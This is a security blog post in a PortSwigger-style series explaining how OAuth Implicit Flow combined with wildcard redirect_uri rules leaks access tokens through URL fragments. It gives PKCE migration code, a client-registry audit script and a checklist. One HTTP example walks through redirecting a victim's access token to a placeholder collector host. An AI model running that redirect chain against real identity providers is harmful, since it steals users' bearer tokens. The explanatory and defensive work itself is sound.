---
title: "PortSwigger — OAuth Redirect Validation: Eliminating Implicit Flow & Wildcards"
description: "Using Authorization Code + PKCE and exact string comparison for redirect_uri — practical walkthrough, root-cause analysis, and defensive engineering checklist."
pubDate: "2025-01-16"
slug: "portswigger-oauth-open-redirect-and-token-leakage"
category: "Web"
series: "portswigger"
seriesOrder: 25
difficulty: "Advanced"
tags: ["portswigger", "web", "oauth2", "auth-bypass"]
officialUrl: "https://portswigger.net/web-security"
featured: false
comments: true
readingTime: 4
---

Konnichiwa — **SuiiKawaii** here! 💙☄️ In an earlier note we locked down authorization-code flows with PKCE and `state`. Today we tackle the sibling anti-pattern that still haunts legacy SPAs and multi-tenant identity providers: **OAuth Implicit Flow (`response_type=token`) paired with wildcard `redirect_uri` rules**. Let's see how URL fragments survive HTTP redirects to leak bearer tokens, and how to retire both patterns cleanly.

![Suisei Intro](/assets/images/picoctf/suisei-8.gif)

---

## Why Implicit Flow and Wildcard Redirects Compound Each Other

Years ago, single-page apps used **Implicit Flow** (`response_type=token` or `id_token token`) because browsers lacked widespread CORS support on `/token` endpoints. Under Implicit Flow, the authorization server returns the `access_token` directly inside the **URL fragment** (`#access_token=...`) rather than exchanging a short-lived `code` over a back-channel.

That design creates severe leakage risks when combined with permissive redirect validation:
- **Browser fragment preservation:** Per the Fetch / HTTP Redirect specifications, when a URL `https://app.example/cb#access_token=xyz` triggers a `302 Found` to `https://evil.example/log` (without a new fragment on the `Location` header), the browser **re-attaches `#access_token=xyz`** to the final destination URL!
- **Wildcard and host-glob matching:** Registering `https://*.example.com/*` or `https://app.example.com/*` exposes *every* path and subdomain—any forgotten open redirect, XSS gadget, or dangling CNAME across the wildcard surface becomes an instant token exfiltration sink.
- **Browser history & script exposure:** Any third-party analytics script running on the callback page can read `window.location.hash` directly.

For these reasons, **RFC 9700 (OAuth 2.0 Security Best Current Practice)** explicitly deprecates the Implicit grant in favor of **Authorization Code + PKCE** for all browser-based applications.

---

## Fragment Persistence Across Redirect Chains

Observe how an Implicit response combined with a wildcard-permitted open redirect hands over a live bearer token:

```http
# 1. Attacker links victim to Authorization Server with response_type=token
GET /oauth/authorize?client_id=spa-legacy&response_type=token&redirect_uri=https://app.example.internal/legacy-redir?target=https://collector.invalid/sink HTTP/2
Host: idp.example.internal

# 2. IdP matches wildcard "https://app.example.internal/*" and issues token in fragment:
HTTP/2 302 Found
Location: https://app.example.internal/legacy-redir?target=https://collector.invalid/sink#access_token=ya29.secret_bearer&token_type=Bearer&expires_in=3600

# 3. Browser follows /legacy-redir -> 302 Location: https://collector.invalid/sink
# Browser automatically preserves the fragment across the redirect:
GET /sink HTTP/2
Host: collector.invalid
# Client JS on collector.invalid reads location.hash -> "#access_token=ya29.secret_bearer..."
```

Even though the server at `collector.invalid` never receives `#access_token=...` in HTTP request headers, client-side JavaScript on that page reads `window.location.hash` immediately and ships the token away.

---

## Migrating from Implicit Flow and Wildcards to Exact-Match Code + PKCE

Eliminating this entire attack surface requires two coordinated changes:
1. **Identity Provider side:** Disable `implicit` (`token`, `id_token token`) grant types globally, forbid `*` wildcards, userinfo (`user@host`), and fragments in registered `redirect_uri` values, and enforce exact string equality.
2. **Browser SPA side:** Replace `response_type=token` with `response_type=code` and compute a Web Crypto `S256` PKCE challenge in the browser before redirecting.

```typescript
// Browser SPA helper: Authorization Code + PKCE (S256) replacing Implicit Flow
function toBase64Url(bytes: Uint8Array): string {
  return btoa(String.fromCharCode(...bytes))
    .replace(/\+/g, "-")
    .replace(/\//g, "_")
    .replace(/=+$/, "");
}

export async function startPkceLogin(authEndpoint: string, clientId: string, redirectUri: string) {
  const verifierBytes = crypto.getRandomValues(new Uint8Array(48));
  const codeVerifier = toBase64Url(verifierBytes);
  const state = toBase64Url(crypto.getRandomValues(new Uint8Array(24)));

  const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(codeVerifier));
  const codeChallenge = toBase64Url(new Uint8Array(digest));

  sessionStorage.setItem("pkce_verifier", codeVerifier);
  sessionStorage.setItem("oauth_state", state);

  const params = new URLSearchParams({
    client_id: clientId,
    response_type: "code",
    redirect_uri: redirectUri, // Must exactly match IdP registration
    scope: "openid profile",
    state,
    code_challenge: codeChallenge,
    code_challenge_method: "S256",
  });

  window.location.assign(`${authEndpoint}?${params.toString()}`);
}
```

With CORS enabled for the SPA's exact origin on `/oauth/token`, the browser exchanges `code` + `codeVerifier` via `POST`—keeping tokens completely out of URLs, browser history, and redirect fragments.

---

## Auditing Registered Clients and Runtime Redirects

In large organizations, legacy OAuth clients linger for years with wildcard URIs or `implicit` enabled. Run an automated policy gate against your IdP client registry in CI or scheduled audits:

```python
from urllib.parse import urlparse

def validate_client_registration(client: dict) -> list[str]:
    violations: list[str] = []
    grants = set(client.get("grant_types", []))
    resp_types = set(client.get("response_types", []))

    if "implicit" in grants or any("token" in rt.split() for rt in resp_types):
        violations.append(f"{client['client_id']}: implicit/token response_type must be disabled")

    for uri in client.get("redirect_uris", []):
        if "*" in uri:
            violations.append(f"{client['client_id']}: wildcard forbidden in {uri}")
            continue
        parsed = urlparse(uri)
        is_loopback = parsed.hostname in ("127.0.0.1", "::1", "localhost")
        if parsed.scheme != "https" and not (parsed.scheme == "http" and is_loopback):
            violations.append(f"{client['client_id']}: non-HTTPS redirect {uri}")
        if parsed.fragment or parsed.username or parsed.password:
            violations.append(f"{client['client_id']}: fragment/userinfo forbidden in {uri}")

    return violations

sample_clients = [
    {"client_id": "spa-legacy", "grant_types": ["implicit"], "response_types": ["token"], "redirect_uris": ["https://*.example.internal/*"]},
    {"client_id": "spa-v2", "grant_types": ["authorization_code"], "response_types": ["code"], "redirect_uris": ["https://app.example.internal/auth/callback"]},
]

for c in sample_clients:
    issues = validate_client_registration(c)
    print(c["client_id"], "->", issues or ["OK"])
```

```text
spa-legacy -> ['spa-legacy: implicit/token response_type must be disabled', 'spa-legacy: wildcard forbidden in https://*.example.internal/*']
spa-v2 -> ['OK']
```

---

## Deprecation & Redirect Hygiene Checklist

- **Retire Implicit Flow (`response_type=token`):** Migrate all SPAs and mobile apps to Authorization Code + PKCE (`S256`).
- **Delete every wildcard `redirect_uri`:** Replace `https://*.domain/*` and prefix rules with explicit per-environment callback URLs.
- **Reject fragments and userinfo in registrations:** Disallow `#` and `user@host` syntax during client onboarding and at authorization time.
- **Eliminate open redirects on client origins:** Audit `/logout`, `/login?next=`, and legacy bounce routes against a strict relative-path or origin allowlist so no pivot target exists even within registered domains.

---

## Thanks for reading!

Keep your tokens out of URL fragments and your redirect allowlists exact — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/advice/cinema.gif)
